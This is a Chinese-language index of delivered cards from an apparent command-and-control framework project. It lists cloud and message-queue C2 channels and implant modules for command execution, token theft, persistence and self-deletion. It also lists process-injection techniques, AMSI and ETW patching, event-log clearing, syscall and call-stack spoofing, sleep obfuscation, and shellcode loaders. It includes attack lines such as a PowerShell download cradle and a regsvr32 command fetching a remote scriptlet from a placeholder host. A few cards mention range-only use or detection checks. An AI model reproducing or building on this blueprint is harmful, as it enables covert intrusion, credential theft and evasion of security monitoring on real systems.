| R-C2X-120 | AWS S3 对象轮询 + SQS 队列通道<br>[cloud/S3对象与SQS队列通道.md](cloud/S3对象与SQS队列通道.md) | 用 SQS ReceiveMessage 唤醒读取 S3 任务对象、PutObject 写结果、成功删除消息并配置 DLQ | 无 | 已交付 |
| R-C2X-121 | Azure Blob Storage/Queue 轮询通道<br>[cloud/AzureBlob与Queue通道.md](cloud/AzureBlob与Queue通道.md) | 用托管标识列举 Blob 与接收 Queue 消息，下载任务、上传结果并按租约/幂等防重 | 无 | 已交付 |
| R-C2X-122 | GCP Cloud Storage/PubSub 通道<br>[cloud/GCS对象与PubSub通道.md](cloud/GCS对象与PubSub通道.md) | 用 ADC 列举 GCS 对象与拉取 Pub/Sub 消息，下载任务、上传结果后确认并配置死信主题 | 无 | 已交付 |
| R-C2X-123 | Cloudflare Worker + KV/D1 轮询端点<br>[cloud/WorkerKV与D1轮询端点.md](cloud/WorkerKV与D1轮询端点.md) | Worker 以 Bearer 令牌校验、D1 原子租约或 KV 队列实现任务下发与结果写入的轮询端点 | 无 | 已交付 |
| R-C2X-124 | Serverless Function URL 轮询端点（AWS Lambda Function URL，204/超时/冷启动）<br>[cloud/LambdaFunctionURL轮询端点.md](cloud/LambdaFunctionURL轮询端点.md) | AWS Lambda Function URL 用 HMAC 与时间戳校验、DynamoDB 条件更新租约任务返回 204/JSON | 无 | 已交付 |
| R-C2X-125 | MQTT 主题 C2 通道（TLS、订阅发布、QoS）<br>[cloud/MQTT主题发布订阅通道.md](cloud/MQTT主题发布订阅通道.md) | Mosquitto mTLS 与 ACL 主题隔离，paho-mqtt 客户端订阅命令主题并发布结果、去重与重连 | 无 | 已交付 |
| R-C2X-126 | Redis List/键空间 C2 通道（认证、TTL、命名空间伪装的测试环境）<br>[cloud/Redis列表键空间通道.md](cloud/Redis列表键空间通道.md) | Redis TLS mTLS 与 ACL 限定命名空间，用 BLMOVE/List 队列收发任务结果并设置 TTL | 无 | 已交付 |
| R-C2X-127 | 预签名 URL 分块上传/下载通道（云存储分块任务与结果）<br>[cloud/预签名URL分块传输通道.md](cloud/预签名URL分块传输通道.md) | S3 分段上传预签名 URL 分块 PUT 任务/结果，校验分片哈希并中止失败上传 | 无 | 已交付 |
| R-C2X-128 | SaaS 通道令牌最小权限、配额与审计检查脚本（配置检查清单/脚本）<br>[cloud/SaaS令牌权限配额审计脚本.md](cloud/SaaS令牌权限配额审计脚本.md) | Python 标准库脚本校验 SaaS manifest 的令牌来源、scope 子集、配额、TTL 与审计告警项并输出 findings | 无 | 已交付 |

## `implant/`（R-C2X-129–146）

**目录用途**：植入体任务模块与操作端：任务路由、命令执行、文件分块、目录/进程枚举、截图、剪贴板、端口扫描、内嵌 SOCKS5、端口转发、令牌模拟、持久化、打包、配置热更新、调度、自删除、操作端 CLI 与端到端联调。

**依赖顺序**：先读 D03、D04 与 129 任务路由；130–144 按模块独立构建和自检，142 配合 143 调度器；145 操作端需配合 95/96 风格的本地服务端，146 在服务端与植入体模块构建完成后做端到端验收。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-129 | 任务分发器与命令路由表<br>[implant/任务分发器与命令路由表.md](implant/任务分发器与命令路由表.md) | 解析 16 字节信封头，校验 magic/长度/CRC 并按 opcode 路由 handler，返回约定错误码 | D03 | 已交付 |
| R-C2X-130 | 命令执行与管道捕获<br>[implant/命令执行与管道捕获.md](implant/命令执行与管道捕获.md) | 用 CreatePipe、CreateProcessW 与 Job Object 执行命令并捕获合并输出，支持超时强杀 | D03 | 已交付 |
| R-C2X-131 | 文件分块上传下载<br>[implant/文件分块上传下载.md](implant/文件分块上传下载.md) | 按块读写 .part 文件并校验 SHA-256，支持窗口/ack 重传与 .part 续传 | D03 | 已交付 |
| R-C2X-132 | 目录枚举与文件查找<br>[implant/目录枚举与文件查找.md](implant/目录枚举与文件查找.md) | 用 FindFirstFileExW/FindNextFileW 迭代枚举目录、记录属性与重解析点并限制深度 | D03 | 已交付 |
| R-C2X-133 | 进程枚举与进程操作<br>[implant/进程枚举与进程操作.md](implant/进程枚举与进程操作.md) | 用 Toolhelp 快照枚举进程/线程，查询路径、架构、会话与用户，并可终止/挂起/恢复 | D03 | 已交付 |
| R-C2X-134 | 屏幕截图与图像编码<br>[implant/屏幕截图与图像编码.md](implant/屏幕截图与图像编码.md) | 用 GDI BitBlt/GetDIBits 抓屏输出 BMP，或用 WIC 编码 PNG，处理失败分支 | D03 | 已交付 |
| R-C2X-135 | 剪贴板读写<br>[implant/剪贴板读写.md](implant/剪贴板读写.md) | 用 OpenClipboard/GetClipboardData/SetClipboardData 读写 CF_UNICODETEXT 并处理占用重试 | D03 | 已交付 |
| R-C2X-136 | 端口扫描与内网探测<br>[implant/端口扫描与内网探测.md](implant/端口扫描与内网探测.md) | 用非阻塞 WinSock connect+select 并发扫描 CIDR/端口，记录 open/closed/filtered 与 banner | D03 | 已交付 |
| R-C2X-137 | 内嵌 SOCKS5 代理<br>[implant/内嵌SOCKS5代理.md](implant/内嵌SOCKS5代理.md) | 在植入体内用 WinSock 实现 SOCKS5 无认证/口令握手与 CONNECT 转发，拒绝 BIND/UDP | D03 | 已交付 |
| R-C2X-138 | 端口转发与清理<br>[implant/端口转发与清理.md](implant/端口转发与清理.md) | 监听回环端口并用 stream_id 帧经控制会话转发，支持背压、空闲关闭与可回收集合清理 | D03 | 已交付 |
| R-C2X-139 | 令牌窃取与模拟<br>[implant/令牌窃取与模拟.md](implant/令牌窃取与模拟.md) | 用 OpenProcessToken/DuplicateTokenEx/ImpersonateLoggedOnUser 模拟目标令牌或创建主令牌进程 | D03 | 已交付 |
| R-C2X-140 | 持久化安装与卸载<br>[implant/持久化安装与卸载.md](implant/持久化安装与卸载.md) | 统一接口安装/卸载服务、计划任务与 Run 启动项并保留回滚记录与失败码 | D03 | 已交付 |
| R-C2X-141 | 文件打包与内存暂存<br>[implant/文件打包与内存暂存.md](implant/文件打包与内存暂存.md) | 遍历目录过滤排除项，按 TAR 或 ZIP store 在内存打包达上限降级临时文件并写 SHA-256 清单 | D03 | 已交付 |
| R-C2X-142 | 配置加载与热更新<br>[implant/配置加载与热更新.md](implant/配置加载与热更新.md) | 从 RCDATA 资源读取 HMAC 校验配置，校验版本/范围后原子热更新并支持回退 | D03、143 | 已交付 |
| R-C2X-143 | 睡眠与抖动调度器<br>[implant/睡眠与抖动调度器.md](implant/睡眠与抖动调度器.md) | 用 GetTickCount64 计算间隔抖动、指数退避、分片可告警等待与 killdate/时间窗调度 | D03 | 已交付 |
| R-C2X-144 | 自删除与痕迹清理<br>[implant/自删除与痕迹清理.md](implant/自删除与痕迹清理.md) | 用 MoveFileEx/FileDispositionInfo/cmd 延迟删除自身并清理自建临时文件与启动项 | D03 | 已交付 |
| R-C2X-145 | 操作端命令行<br>[implant/操作端命令行.md](implant/操作端命令行.md) | Python argparse 实现 sessions/task/result/logs 子命令，经 HTTP 与本地模拟服务端交互并映射退出码 | D04 | 已交付 |
| R-C2X-146 | 端到端联调脚本<br>[implant/端到端联调脚本.md](implant/端到端联调脚本.md) | Python 单脚本启动模拟控制端与植入体/代理，断言健康检查、任务下发、回显、错误码、分块哈希与超时并清理 | D03、D04、95、129–131、143 | 已交付 |


## 扩展代码卡（R-C2X-147–275）

**目录用途**：R-C2X-147 起的扩展代码卡（注入扩展、加载器与脚本宿主、AMSI/ETW/系统调用规避、白加黑与持久化、端点与内核、跨平台与云容器）。交付时落在本目录或对应子目录。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-147 | 全局钩子注入<br>[全局钩子注入.md](全局钩子注入.md) | 注入侧 LoadLibraryW(<HOOK_DLL>)（或 GetModuleHandleW）取模块句柄 → GetProcAddress(h… | 见卡内前提 | 已交付 |
| R-C2X-148 | 线程执行劫持<br>[线程执行劫持.md](线程执行劫持.md) | OpenThread(THREAD_GET_CONTEXT + THREAD_SET_CONTEXT + THREAD_SUSPEND_RESU… | 见卡内前提 | 已交付 |
| R-C2X-149 | 特殊用户 APC 注入<br>[特殊用户APC注入.md](特殊用户APC注入.md) | OpenProcess(PROCESS_VM_OPERATION + PROCESS_VM_WRITE + PROCESS_VM_READ) →… | 见卡内前提 | 已交付 |
| R-C2X-150 | Atom 表注入<br>[Atom表注入.md](Atom表注入.md) | GlobalAddAtomW(<ATOM_DATA>) 把编码后的数据写入会话全局 Atom 表并记 ATOM（0xC000–0xFFFF） | 见卡内前提 | 已交付 |
| R-C2X-151 | 回调函数注入<br>[回调函数注入.md](回调函数注入.md) | OpenProcess(PROCESS_CREATE_THREAD + PROCESS_VM_OPERATION + PROCESS_VM_WR… | 见卡内前提 | 已交付 |
| R-C2X-152 | 窗口过程替换注入<br>[窗口过程替换注入.md](窗口过程替换注入.md) | 先 EnumWindows/FindWindowW(<WINDOW_CLASS>, <WINDOW_TITLE>) 找窗口并 GetWindow… | 见卡内前提 | 已交付 |
| R-C2X-153 | 异常处理执行链注入<br>[异常处理执行链注入.md](异常处理执行链注入.md) | VEH 分支：VirtualAllocEx + WriteProcessMemory 在目标写 handler（签名 LONG CALLBACK… | 见卡内前提 | 已交付 |
| R-C2X-154 | Instrumentation Callback 执行劫持<br>[InstrumentationCallback执行劫持.md](InstrumentationCallback执行劫持.md) | OpenProcess(PROCESS_SET_INFORMATION + PROCESS_QUERY_INFORMATION)（或直接用当前进… | 见卡内前提 | 已交付 |
| R-C2X-155 | 模块镂空与 Phantom DLL<br>[模块镂空与PhantomDLL.md](模块镂空与PhantomDLL.md) | 变体 A（模块镂空）：在目标内 LoadLibraryW(<DECOY_DLL>)（远线程或 APC）→ 取模块基址（目标内 GetModule… | 见卡内前提 | 已交付 |
| R-C2X-156 | 节映射注入增强<br>[节映射注入增强.md](节映射注入增强.md) | 匿名节分支：NtCreateSection(&hSec, SECTION_ALL_ACCESS, nullptr, nullptr, PAGE_… | 见卡内前提 | 已交付 |
| R-C2X-157 | 事务镂空注入<br>[事务镂空注入.md](事务镂空注入.md) | CreateTransaction(nullptr, nullptr, 0, 0, 0, nullptr, &hTx) → CreateFile… | 见卡内前提 | 已交付 |
| R-C2X-158 | 入口点覆写注入<br>[入口点覆写注入.md](入口点覆写注入.md) | CreateProcessW(<HOST_EXE>, ..., CREATE_SUSPENDED + CREATE_UNICODE_ENVIRO… | 见卡内前提 | 已交付 |
| R-C2X-159 | 跨进程注入权限准备<br>[跨进程注入权限准备.md](跨进程注入权限准备.md) | OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES + TOKEN_QU… | 见卡内前提 | 已交付 |
| R-C2X-160 | LdrLoadDll 反射调用注入<br>[LdrLoadDll反射调用注入.md](LdrLoadDll反射调用注入.md) | OpenProcess(PROCESS_CREATE_THREAD + PROCESS_VM_OPERATION + PROCESS_VM_WR… | 见卡内前提 | 已交付 |
| R-C2X-161 | 间接系统调用与调用栈伪造组合注入<br>[间接系统调用与栈伪造注入.md](间接系统调用与栈伪造注入.md) | 对接 R-C2X-33/34/36：先从 ntdll 导出表取 SSN（按 4C 8B D1 B8 ?? ?? ?? ?? 取号，被 hook… | 见卡内前提 | 已交付 |
| R-C2X-162 | 注入清理与回滚<br>[注入清理与回滚.md](注入清理与回滚.md) | 每次注入写一条 UndoRecord{pid, base, size, origProtect, origBytes[64], patchedA… | 见卡内前提 | 已交付 |
| R-C2X-163 | WOW64 跨架构注入<br>[WOW64跨架构注入.md](WOW64跨架构注入.md) | 先判架构：IsWow64Process2(hTarget, &processMachine, &nativeMachine)，processMa… | 见卡内前提 | 已交付 |
| R-C2X-164 | NtContinue 上下文恢复注入<br>[NtContinue上下文恢复注入.md](NtContinue上下文恢复注入.md) | OpenProcess(PROCESS_VM_OPERATION + PROCESS_VM_WRITE + PROCESS_VM_READ)、O… | 见卡内前提 | 已交付 |
| R-C2X-165 | 注入目标探测与安全选择<br>[注入目标探测与安全选择.md](注入目标探测与安全选择.md) | 枚举：CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS) 或 NtQuerySystemInformati… | 见卡内前提 | 已交付 |
| R-C2X-166 | 注入验证靶进程与观测脚本<br>[注入验证靶进程与观测脚本.md](注入验证靶进程与观测脚本.md) | 靶进程 <TARGET_BIN>（C++17，--mode gui/console/alertable）：gui 建顶层窗口跑 GetMessa… | 见卡内前提 | 已交付 |
| R-C2X-167 | .NET 反射加载器增强<br>[dotnet/反射加载器增强.md](dotnet/反射加载器增强.md) | Assembly.Load(byte[]) → GetType → GetMethod("Run").Invoke(null, args) | 见卡内前提 | 已交付 |
| R-C2X-168 | .NET 无文件执行：Add-Type 内存编译<br>[dotnet/AddType内存编译.md](dotnet/AddType内存编译.md) | PowerShell 侧 Add-Type -TypeDefinition (Get-Content <CS_FILE> -Raw) -Lang… | 见卡内前提 | 已交付 |
| R-C2X-169 | CLR Profiling API + JIT hook 骨架<br>[dotnet/CLR分析器JITHook骨架.md](dotnet/CLR分析器JITHook骨架.md) | 实现 COM 回调 ICorProfilerCallback::Initialize 返回 COR_PRF_MONITOR_JIT_COMPIL… | 见卡内前提 | 已交付 |
| R-C2X-170 | CLR 方法体替换<br>[dotnet/CLR方法体替换.md](dotnet/CLR方法体替换.md) | 在 JITCompilationStarted 中：GetFunctionInfo 得 ModuleID/mdToken → GetILFunc… | 见卡内前提 | 已交付 |
| R-C2X-171 | PowerShell 编码执行与下载 cradle<br>[scripts/编码命令下载执行链.md](scripts/编码命令下载执行链.md) | 生成侧 [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes((Get-Con… | 见卡内前提 | 已交付 |
| R-C2X-172 | PowerShell Runspace/反射内存加载<br>[scripts/Runspace内存加载.md](scripts/Runspace内存加载.md) | 方式一：[Reflection.Assembly]::Load([Convert]::FromBase64String($b64)) → $as… | 见卡内前提 | 已交付 |
| R-C2X-173 | PowerShell 约束语言模式（CLM）状态探测脚本<br>[scripts/约束语言模式探测.md](scripts/约束语言模式探测.md) | 读取 $ExecutionContext.SessionState.LanguageMode（FullLanguage/ConstrainedL… | 见卡内前提 | 已交付 |
| R-C2X-174 | VBScript/JScript 脚本宿主加载<br>[scripts/脚本宿主COM加载.md](scripts/脚本宿主COM加载.md) | 宿主 cscript.exe //nologo //B <SCRIPT_FILE> 或 wscript.exe //B <SCRIPT_FILE… | 见卡内前提 | 已交付 |
| R-C2X-175 | HTA 应用启动链<br>[scripts/HTA应用启动链.md](scripts/HTA应用启动链.md) | 模板：<html><head><HTA:APPLICATION ID="app" APPLICATIONNAME="<APP_NAME>" SH… | 见卡内前提 | 已交付 |
| R-C2X-176 | WSF/JScript XML 脚本<br>[scripts/WSF脚本参数与COM.md](scripts/WSF脚本参数与COM.md) | .wsf 结构：<?xml version="1.0"?><package><job id="<JOB_ID>"><script languag… | 见卡内前提 | 已交付 |
| R-C2X-177 | Regsvr32 scriptlet 启动链与 LOLBIN 对照<br>[scripts/Regsvr32Scriptlet与LOLBIN对照.md](scripts/Regsvr32Scriptlet与LOLBIN对照.md) | 远程：regsvr32.exe /s /n /u /i:"http://<HOST>/<FILE>.sct" scrobj.dll | 见卡内前提 | 已交付 |
| R-C2X-178 | MSBuild 内联任务执行配置<br>[dotnet/MSBuild内联任务.md](dotnet/MSBuild内联任务.md) | .proj 模板：<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com… | 见卡内前提 | 已交付 |
| R-C2X-179 | InstallUtil 安装器类执行链<br>[dotnet/InstallUtil安装器类.md](dotnet/InstallUtil安装器类.md) | C#：[System.ComponentModel.RunInstaller(true)] public class <CLASS_NAME>… | 见卡内前提 | 已交付 |
| R-C2X-180 | LNK 快捷方式生成器<br>[scripts/LNK快捷方式生成.md](scripts/LNK快捷方式生成.md) | PowerShell：$ws = New-Object -ComObject WScript.Shell → $l = $ws.CreateSh… | 见卡内前提 | 已交付 |
| R-C2X-181 | 自解压/压缩包与 ISO/IMG 投递包装<br>[scripts/自解压与镜像投递包装.md](scripts/自解压与镜像投递包装.md) | 压缩包：Compress-Archive -Path <PAYLOAD_DIR>\* -DestinationPath <ZIP_PATH> -… | 见卡内前提 | 已交付 |
| R-C2X-182 | PE 加壳器骨架<br>[pe/PE加壳器骨架.md](pe/PE加壳器骨架.md) | 生成侧：读取 IMAGE_DOS_HEADER → IMAGE_NT_HEADERS64 → 遍历节表，新增 .pack 节（VirtualAd… | 见卡内前提 | 已交付 |
| R-C2X-183 | PE 导入隐藏与 API 哈希解析加载器<br>[pe/API哈希解析加载器.md](pe/API哈希解析加载器.md) | 编译期 constexpr 计算哈希（djb2：h = h * 33 + c | 见卡内前提 | 已交付 |
| R-C2X-184 | Shellcode 编码器：UUID/IPv4/IPv6/MAC 编码与解码加载<br>[pe/UUID与地址编码加载.md](pe/UUID与地址编码加载.md) | 编码侧 Python 3.10+（uuid、socket 标准库）：shellcode 先补 \x90 至 16 字节整数倍（MAC 模式补至… | 见卡内前提 | 已交付 |
| R-C2X-185 | Shellcode 分块加载与逐块解密<br>[pe/分块解密加载.md](pe/分块解密加载.md) | 块格式：MAGIC(4B "STG1") + SEQ(4B) + LEN(4B) + CRC32(4B) + DATA(按 AES-CTR 或… | 见卡内前提 | 已交付 |
| R-C2X-186 | BOF 扩展：Beacon API 模拟层<br>[pe/BOF运行器BeaconAPI模拟层.md](pe/BOF运行器BeaconAPI模拟层.md) | 最小导出（__declspec(dllexport)，x64 调用约定与官方一致）：void BeaconDataParse(datap* pa… | 见卡内前提 | 已交付 |
| R-C2X-187 | 反射式 DLL 加载器（sRDI 风格转换与注入）<br>[pe/sRDI风格反射DLL加载器.md](pe/sRDI风格反射DLL加载器.md) | 流程：LoadLibrary(<REF_DLL>) 取模块基址 → 解析导出目录（或取导出 ReflectiveLoader）→ RVA 转文件… | 见卡内前提 | 已交付 |
| R-C2X-188 | Rust 版 Shellcode 加载器<br>[multi/RustShellcode加载器.md](multi/RustShellcode加载器.md) | windows crate：VirtualAlloc(None, sc.len(), MEM_COMMIT 与 MEM_RESERVE 组合标志… | 见卡内前提 | 已交付 |
| R-C2X-189 | Nim 版 Shellcode 加载器<br>[multi/NimShellcode加载器.md](multi/NimShellcode加载器.md) | import winim/lean | 见卡内前提 | 已交付 |
| R-C2X-190 | Zig 版 Shellcode 加载器<br>[multi/ZigShellcode加载器.md](multi/ZigShellcode加载器.md) | const std = @import("std"); const win = std.os.windows; const sc = @embe… | 见卡内前提 | 已交付 |
| R-C2X-191 | AMSI AmsiOpenSession 补丁<br>[AMSI/AmsiOpenSession会话失效补丁.md](AMSI/AmsiOpenSession会话失效补丁.md) | LoadLibraryW(L"amsi.dll") → GetProcAddress("AmsiOpenSession") → VirtualP… | 见卡内前提 | 已交付 |
| R-C2X-192 | AMSI AmsiInitialize 返回值补丁或空上下文<br>[AMSI/AmsiInitialize返回失败补丁.md](AMSI/AmsiInitialize返回失败补丁.md) | LoadLibraryW(L"amsi.dll") → GetProcAddress("AmsiInitialize") → VirtualPr… | 见卡内前提 | 已交付 |
| R-C2X-193 | AMSI Provider COM 注册劫持（仅自备/靶场，写 CLSID 注册、加载与卸载）<br>[AMSI/AMSIProvider注册劫持与卸载.md](AMSI/AMSIProvider注册劫持与卸载.md) | 自写 x64 COM DLL：DllGetClassObject → IClassFactory::CreateInstance 返回实现 IA… | 见卡内前提 | 已交付 |
| R-C2X-194 | 硬件断点 AMSI 绕过（Dr0 拦截 AmsiScanBuffer 返回 E_INVALIDARG，VEH 处理）<br>[AMSI/硬件断点AMSI绕过.md](AMSI/硬件断点AMSI绕过.md) | AddVectoredExceptionHandler(1, Handler) → GetProcAddress(amsi!AmsiScanBu… | 见卡内前提 | 已交付 |
| R-C2X-195 | ETW EtwEventWriteString 补丁<br>[ETW/EtwEventWriteString补丁.md](ETW/EtwEventWriteString补丁.md) | GetModuleHandleW(L"ntdll.dll") → GetProcAddress("EtwEventWriteString") →… | 见卡内前提 | 已交付 |
| R-C2X-196 | ETW EtwEventWriteTransfer 补丁<br>[ETW/EtwEventWriteTransfer补丁.md](ETW/EtwEventWriteTransfer补丁.md) | GetProcAddress(ntdll, "EtwEventWriteTransfer") → 备份入口 → VirtualProtect →… | 见卡内前提 | 已交付 |
| R-C2X-197 | ETW EtwEventRegister 返回值篡改 / provider 用户态抑制<br>[ETW/EtwEventRegister返回值篡改.md](ETW/EtwEventRegister返回值篡改.md) | GetProcAddress(ntdll, "EtwEventRegister") → 保存原函数 → 方案 A：入口覆写为 B8 05 00… | 见卡内前提 | 已交付 |
| R-C2X-198 | NtTraceControl 停用指定 ETW 会话（仅靶场）<br>[ETW/NtTraceControl停用会话.md](ETW/NtTraceControl停用会话.md) | QueryAllTracesW(0, NULL, &count) → 分配 EVENT_TRACE_PROPERTIES → QueryAllT… | 见卡内前提 | 已交付 |
| R-C2X-199 | ETW TI 与内核路径覆盖边界验证脚本<br>[ETW/TI内核路径覆盖边界验证.md](ETW/TI内核路径覆盖边界验证.md) | PowerShell 脚本：logman query providers 或 TdhEnumerateProviders 确认 Microsof… | 见卡内前提 | 已交付 |
| R-C2X-200 | x64 用户态 inline hook 引擎<br>[hook/x64内联钩子引擎.md](hook/x64内联钩子引擎.md) | VirtualAlloc(近 ±2GB 内搜索, PAGE_EXECUTE_READWRITE) 建 trampoline → 长度解码器逐条取… | 见卡内前提 | 已交付 |
| R-C2X-201 | IAT/EAT Hook 与恢复<br>[hook/IAT与EAT钩子与恢复.md](hook/IAT与EAT钩子与恢复.md) | IAT：GetModuleHandleW(<MODULE_NAME>) → 解析 IMAGE_NT_HEADERS → IMAGE_DIRECT… | 见卡内前提 | 已交付 |
| R-C2X-202 | 用户态钩子扫描器（磁盘与内存节区比对、EDR 模块与钩子清单）<br>[hook/用户态钩子扫描器.md](hook/用户态钩子扫描器.md) | CreateToolhelp32Snapshot(TH32CS_SNAPMODULE、<TARGET_PID>) → Module32First… | 见卡内前提 | 已交付 |
| R-C2X-203 | ntdll 按函数脱钩恢复（从干净副本/ KnownDlls 逐函数恢复被 hook 导出）<br>[hook/ntdll逐函数脱钩恢复.md](hook/ntdll逐函数脱钩恢复.md) | GetModuleHandleW(L"ntdll.dll") 取已加载基址 → NtOpenSection(\KnownDlls\ntdll.d… | 见卡内前提 | 已交付 |
| R-C2X-204 | 硬件断点 Hook（Dr0–Dr7 + SetThreadContext + VEH 转发）<br>[hook/硬件断点Hook与VEH转发.md](hook/硬件断点Hook与VEH转发.md) | AddVectoredExceptionHandler(1, Handler) → Thread32First/Thread32Next 枚举线… | 见卡内前提 | 已交付 |
| R-C2X-205 | 进程缓解策略探测（CFG/CET/Shadow Stack/ACG 查询与判读）<br>[hook/进程缓解策略探测.md](hook/进程缓解策略探测.md) | OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, <TARGET_PID>) → Ge… | 见卡内前提 | 已交付 |
| R-C2X-206 | ETW/AMSI 遥测自检脚本（provider 枚举、事件缺失对照）<br>[ETW/遥测自检脚本.md](ETW/遥测自检脚本.md) | PowerShell 脚本：logman query providers 输出筛选安全/AMSI 相关 provider，读取注册表 HKLM\… | 见卡内前提 | 已交付 |
| R-C2X-207 | Windows 事件日志清理验证脚本（ClearEventLog/wevtutil，仅隔离靶场并附恢复）<br>[ETW/事件日志清理验证脚本.md](ETW/事件日志清理验证脚本.md) | 先保留恢复点：靶场虚拟机快照 + wevtutil epl <LOG_NAME> <BACKUP_EVTX>、wevtutil gl <LOG_… | 见卡内前提 | 已交付 |
| R-C2X-208 | FreshyCalls：按导出函数地址排序解析 SSN<br>[syscall/FreshyCalls排序解析SSN.md](syscall/FreshyCalls排序解析SSN.md) | GetModuleHandleW(L"ntdll.dll") → 解析 PE 导出目录 AddressOfNames/AddressOfName… | 见卡内前提 | 已交付 |
| R-C2X-209 | TartarusGate：检查 jmp 跳转模式提取 SSN<br>[syscall/TartarusGate跳转提取SSN.md](syscall/TartarusGate跳转提取SSN.md) | 读目标 Nt* 入口前 32 字节：4C 8B D1 B8 <imm32> 直接取 SSN | 见卡内前提 | 已交付 |
| R-C2X-210 | RecycledGate：复用 ntdll 网关/gadget 的系统调用<br>[syscall/RecycledGate复用网关.md](syscall/RecycledGate复用网关.md) | 对照 RecycledGate 公开实现：解析 ntdll 导出并按哈希匹配目标 Nt* → 以 Hellsgate/Halosgate/Tar… | 见卡内前提 | 已交付 |
| R-C2X-211 | 间接系统调用桩（仅设置 eax/r10，跳到 ntdll `syscall; ret` gadget）<br>[syscall/间接系统调用桩.md](syscall/间接系统调用桩.md) | 定位 gadget：GetProcAddress(ntdll, "NtClose") → 扫描桩体匹配 4C 8B D1 B8 ?? ?? ??… | 见卡内前提 | 已交付 |
| R-C2X-212 | 直接系统调用注入链（NtAllocateVirtualMemory → NtWriteVirtualMemory → NtCreateThreadEx 全 syscall）<br>[syscall/直接系统调用注入链.md](syscall/直接系统调用注入链.md) | 运行时解析各函数 SSN 并生成直接 syscall 桩（自写可执行页内 4C 8B D1 B8 <SSN> 0F 05 C3）→ NtAllo… | 见卡内前提 | 已交付 |
| R-C2X-213 | 系统调用 + 调用栈伪造组合（SilentMoonwalk 风格栈帧构造）<br>[spoof/SilentMoonwalk栈帧构造.md](spoof/SilentMoonwalk栈帧构造.md) | 解析 kernel32/ntdll 的 .pdata（RUNTIME_FUNCTION）与 UNWIND_INFO，计算目标合法帧（如 kern… | 见卡内前提 | 已交付 |
| R-C2X-214 | 线程栈伪造（挂起线程构造返回地址链后恢复）<br>[spoof/挂起线程栈帧伪造.md](spoof/挂起线程栈帧伪造.md) | CreateThread(..., CREATE_SUSPENDED, ...) 或 NtCreateThreadEx(CREATE_SUSPE… | 见卡内前提 | 已交付 |
| R-C2X-215 | ThreadStackSpoofer（睡眠期间隐藏线程调用栈）<br>[spoof/ThreadStackSpoofer睡眠隐藏.md](spoof/ThreadStackSpoofer睡眠隐藏.md) | 在 kernel32!Sleep（或 ntdll!NtDelayExecution）入口装 inline hook → 替代函数先 RtlCap… | 见卡内前提 | 已交付 |
| R-C2X-216 | Ekko 变体：ROP/NtContinue sleep mask<br>[sleep/Ekko变体NtContinue睡眠掩码.md](sleep/Ekko变体NtContinue睡眠掩码.md) | CreateEventW 建事件、CreateTimerQueueTimer 注册回调 → RtlCaptureContext(&savedCt… | 见卡内前提 | 已交付 |
| R-C2X-217 | Foliage APX/异常触发变体睡眠混淆<br>[sleep/FoliageAPX异常触发睡眠混淆.md](sleep/FoliageAPX异常触发睡眠混淆.md) | 对照 Foliage 公开实现（APC 链）：CreateEventW 建事件 → CreateThread(..., CREATE_SUSPE… | 见卡内前提 | 已交付 |
| R-C2X-218 | CreateWaitableTimerEx + SetWaitableTimer + NtContinue 睡眠混淆<br>[sleep/可等待计时器NtContinue睡眠混淆.md](sleep/可等待计时器NtContinue睡眠混淆.md) | CreateWaitableTimerExW(NULL, NULL, CREATE_WAITABLE_TIMER_HIGH_RESOLUTION… | 见卡内前提 | 已交付 |
| R-C2X-219 | 堆加密与敏感字符串隐藏（堆分配加密容器、按需解密）<br>[memory/堆加密容器与按需解密.md](memory/堆加密容器与按需解密.md) | 自写 EncryptedHeap 容器：构造时 HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, si… | 见卡内前提 | 已交付 |
| R-C2X-220 | PAGE_NOACCESS/VEH 分页守卫按需解密执行<br>[memory/分页守卫按需解密执行.md](memory/分页守卫按需解密执行.md) | VirtualAlloc(NULL, total, MEM_COMMIT、MEM_RESERVE, PAGE_READWRITE) → 写入按页… | 见卡内前提 | 已交付 |
| R-C2X-221 | 内存伪装与模块偏好（私有可执行页最小化、映像节区偏好、映射合法性）<br>[memory/私有可执行页与映像节偏好.md](memory/私有可执行页与映像节偏好.md) | 分配阶段只用 VirtualAlloc(..., PAGE_READWRITE)，仅在调用窗口 VirtualProtect(..., PAGE… | 见卡内前提 | 已交付 |
| R-C2X-222 | 编译期字符串加密与运行时栈解密（宏/模板实现）<br>[memory/编译期字符串加密与栈解密.md](memory/编译期字符串加密与栈解密.md) | template<size_t N, uint8_t Seed> struct EncStr { char data[N]; constexpr… | 见卡内前提 | 已交付 |
| R-C2X-223 | 句柄权限降级与冗余句柄清理<br>[handle/句柄权限降级与冗余句柄清理.md](handle/句柄权限降级与冗余句柄清理.md) | OpenProcess(PROCESS_ALL_ACCESS, FALSE, <TARGET_PID>) → DuplicateHandle(h… | 见卡内前提 | 已交付 |
| R-C2X-224 | 睡眠混淆检测对照脚本（加密期/唤醒期内存扫描与 VAD 对照）<br>[sleep/睡眠混淆内存对照扫描脚本.md](sleep/睡眠混淆内存对照扫描脚本.md) | PowerShell 7 脚本内联 C# P/Invoke：OpenProcess(PROCESS_QUERY_INFORMATION、PROC… | 见卡内前提 | 已交付 |
| R-C2X-225 | PEB/线程隐藏标志与 NtSetInformationThread(ThreadHideFromDebugger)<br>[hook/调试隐藏标志与ThreadHideFromDebugger.md](hook/调试隐藏标志与ThreadHideFromDebugger.md) | NtQueryInformationProcess(GetCurrentProcess(), ProcessBasicInformation(0… | 见卡内前提 | 已交付 |
| R-C2X-226 | `.local` 文件 DLL 重定向<br>[sideload/本地目录重定向配置.md](sideload/本地目录重定向配置.md) | 在自备宿主目录创建 <HOST_EXE>.local 目录并把 <DLL_NAME> 放入其中（或建零字节 <HOST_EXE>.local 文… | 见卡内前提 | 已交付 |
| R-C2X-228 | App Paths 与 PATH 环境变量侧加载<br>[sideload/AppPaths与PATH侧加载.md](sideload/AppPaths与PATH侧加载.md) | RegSetKeyValueW(HKCU, "Software\Microsoft\Windows\CurrentVersion\App Pat… | 见卡内前提 | 已交付 |
